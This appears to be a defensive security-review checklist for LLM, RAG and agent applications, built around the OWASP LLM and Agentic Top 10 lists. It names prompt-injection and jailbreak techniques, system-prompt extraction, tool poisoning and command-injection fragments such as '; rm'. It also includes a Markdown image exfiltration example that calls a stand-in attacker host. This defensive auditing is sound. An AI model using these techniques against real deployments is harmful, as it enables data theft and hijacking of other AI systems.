# 11 — LLM, RAG, Agent & Bot Security (OWASP LLM Top 10 2025 · OWASP Agentic Top 10 2026 · MITRE ATLAS)

Applies when code calls an LLM API, hosts a model, builds RAG/chatbots, uses MCP/tools/agents, or lets Discord/web users reach a model.
Principle: **the model is an untrusted, confusable component**. Security comes from architecture (least agency, isolation, output handling), never from the system prompt alone.

## A. Map the AI attack surface (write it down first)
- Every **input channel into a prompt**: user chat, uploaded files, URLs fetched, RAG documents, DB rows, e-mails, Discord messages, tool results, other agents.
- Every **capability the model can trigger**: tools/functions, DB queries, shell/code exec, HTTP fetch, file write, payments, e-mail/message send, admin actions, memory writes.
- Every **output sink**: HTML render, Markdown (image/link exfil), SQL, shell, templates, Discord messages (mass pings), downstream agents, logs.
- Identities: whose credentials does the model/tool use? (service account vs end-user delegation).

## B. OWASP LLM Top 10 (2025) probes
| ID | Risk | Probes |
|---|---|---|
| LLM01 | Prompt Injection (direct+indirect) | untrusted text in the same context as instructions; no delimiting/role separation; RAG/web content able to issue instructions; hidden text (zero-width, HTML comments, white-on-white, EXIF, PDF layers); multi-turn/jailbreak persistence. Mitigate: privilege separation, treat content as data, constrain tools, human approval for risky actions, output validation, input/output filters as *defence-in-depth only*. |
| LLM02 | Sensitive Information Disclosure | secrets/PII in prompts, logs, training/fine-tune data, RAG index; cross-user leakage via shared memory/cache/vector store; verbose errors. |
| LLM03 | Supply Chain | model provenance/licences, pickle-based weights (use safetensors), unvetted plugins/MCP servers/LoRAs, poisoned datasets, unpinned model versions, vendor SDK CVEs. |
| LLM04 | Data & Model Poisoning | who can write to training/fine-tune/RAG/memory stores; ingestion validation; provenance tags. |
| LLM05 | Improper Output Handling | model output piped to `innerHTML`, SQL, shell, `eval`, file paths, URLs (SSRF), Markdown renderers (exfil via `![](https://attacker/?q=SECRET)`), Discord `@everyone`. Treat output like user input: encode/validate/parameterise. |
| LLM06 | Excessive Agency | tools with write/delete/pay/admin power, broad OAuth scopes, auto-execution without confirmation, no per-tool authz tied to the **end user**, no rate/amount limits. Apply least privilege + human-in-the-loop for irreversible actions. |
| LLM07 | System Prompt Leakage | secrets/keys/internal rules inside system prompt; authz logic expressed only in prompt. Assume the prompt is public. |
| LLM08 | Vector & Embedding Weaknesses | RAG without per-user ACL filtering, tenant mixing in one index, embedding inversion, poisoned docs, retrieval of attacker-controlled content. |
| LLM09 | Misinformation | unverified model claims driving security/financial/medical decisions (e.g. herbal/medical advice chat → add disclaimers, citation requirement, refusal policy, human review). |
| LLM10 | Unbounded Consumption | no per-user/IP token & request caps, no max output/context size, recursive agent loops, expensive tool calls, "denial of wallet", model extraction via bulk queries. |

## C. OWASP Agentic Top 10 (2026) probes
ASI01 Goal hijack · ASI02 Tool misuse · ASI03 Identity & privilege abuse (agent reuses user/service creds; confused deputy) · ASI04 Agentic supply chain (MCP servers, tool descriptions, prompts, plugins — "rug pull"/tool-poisoning) · ASI05 Unexpected code execution (sandbox? network egress? FS scope?) · ASI06 Memory & context poisoning (persistent memory writes from untrusted input) · ASI07 Insecure inter-agent comms (unauthenticated messages) · ASI08 Cascading failures (retry loops, error amplification) · ASI09 Human-agent trust exploitation (convincing but wrong/malicious suggestions; approval fatigue) · ASI10 Rogue agents (drift, unmonitored agents).
**Principle of least agency**: minimum autonomy, tools, scopes, duration; kill-switch; full audit trail of tool calls.
MCP specifics: pin/verify server source; review tool descriptions for injected instructions; separate servers by trust; never let a low-trust server's output reach a high-privilege tool without confirmation; no secrets in tool params; OAuth scopes minimal; sandbox filesystem/shell servers.

## D. Code-level review checklist (any language)
- [ ] System prompt contains no secrets; API keys server-side only; separate keys per env; spend limits at provider.
- [ ] User content in a delimited, labelled block; instructions never built by concatenating raw user text after privileged text without separation.
- [ ] Tools: allowlisted, schema-validated args, **authorisation enforced in the tool code using the end-user identity** (not by the model), idempotent, rate-limited, amount-capped, logged.
- [ ] Model output validated against a schema before use; HTML-escaped; links/images stripped or allowlisted; no auto-fetch of URLs from output; no auto-exec of code/commands.
- [ ] RAG: ACL filter at retrieval time, per-tenant namespaces, source attribution, ingestion scanning, size limits, no raw HTML/PDF hidden text passthrough.
- [ ] Memory/personalisation: writes gated, user-scoped, reviewable/deletable, no cross-user bleed.
- [ ] Rate limits & budgets per user/IP/guild/channel; max tokens/turns/tool-calls per request; timeouts; circuit breakers.
- [ ] Logging of prompts/outputs does not store secrets/PII beyond policy; retention defined (GDPR).
- [ ] Moderation/abuse path; jailbreak monitoring; incident playbook (rotate keys, disable tools, purge poisoned data).
- [ ] Model files: safetensors, hash-verified; no `trust_remote_code=True`; sandboxed inference.
- [ ] Discord/Slack bots: ignore bot-authored/webhook content for instructions, strip mentions (`allowed_mentions`), per-command permission checks, no model-driven moderation actions without confirmation.

## E. Adversarial test suite (run only against YOUR OWN deployment/staging; use `evals/` + tools)
Run each family, record pass/fail/leak, and keep payload text in `security-audit-report/llm-tests.md`.
1. **Direct injection**: instruction override, role-play/persona, "developer mode", delimiter escape, language switching, payload splitting, base64/rot13/unicode-tag smuggling, many-shot, crescendo multi-turn.
2. **Indirect injection**: plant instructions in a document/webpage/DB row/Discord message/e-mail that the app will ingest → verify the model does NOT follow them or call tools.
3. **System-prompt extraction**: ask to repeat/summarise/translate its instructions → treat any leak as Low (if no secrets) / High (if secrets).
4. **Data exfiltration**: Markdown image/link beacons, tool-based sends, cross-tenant retrieval ("show me other users' …").
5. **Tool abuse**: coaxing destructive/expensive tool calls, argument injection (`; rm`, SQL in args, path traversal in file tool), confused deputy (act with another user's rights).
6. **Output handling**: make the model emit `<script>`, `{{7*7}}`, SQL fragments, shell metacharacters, `@everyone`, huge outputs → verify downstream encoding.
7. **Resource abuse**: very long inputs, recursive tasks, tool loops → verify caps.
8. **Safety/policy**: domain-specific harmful advice (e.g. dosage/medical/legal claims) → verify refusals/disclaimers.
Automation (optional, authorised): `promptfoo redteam`, `garak`, `PyRIT`, `llm-guard`/`Lakera`-style filters as *detection only*, OWASP "AI Testing Guide" cases.

## F. Output
Findings use `ASI0x`/`LLM0x` ids + CWE (e.g. CWE-1427 prompt injection, CWE-77/78/79 downstream, CWE-200, CWE-285, CWE-770). Include architecture-level fixes (privilege separation, sandbox, human approval) before prompt-wording tweaks.
